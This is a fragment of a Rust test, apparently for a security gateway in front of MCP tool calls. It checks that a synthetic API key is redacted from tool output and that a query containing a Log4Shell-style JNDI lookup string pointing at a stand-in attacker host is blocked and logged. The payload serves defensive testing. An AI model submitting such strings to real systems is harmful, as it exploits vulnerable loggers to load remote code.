        call_json["result"]["_meta"]["wolfgang_redactions"]
            .as_u64()
            .unwrap()
            >= 1
    );
    let tool_text = call_json["result"]["content"][0]["text"].as_str().unwrap();
    assert!(!tool_text.contains("sk-proj-synthetic9876543210abcdef9876"));

    // MCP tools/call blocks exploit payloads fail-closed with JSON-RPC error -32003!
    let blocked_resp = app
        .oneshot(
            Request::post("/v1/mcp")
                .header("content-type", "application/json")
                .body(Body::from(
                    json!({
                        "jsonrpc": "2.0",
                        "id": 4,
                        "method": "tools/call",
                        "params": {
                            "name": "search_query",
                            "arguments": {"query": "${jndi:ldap://evil.invalid/x}"}
                        }
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    let blocked_json = json_body(blocked_resp).await;
    assert_eq!(blocked_json["error"]["code"], -32003);
    assert!(
        pipeline
            .ethos_list_deeds(Some("mcp-client"), 10)
            .iter()
            .any(|d| d.matter.contains("Wolfgang blocked MCP tool"))
    );
}
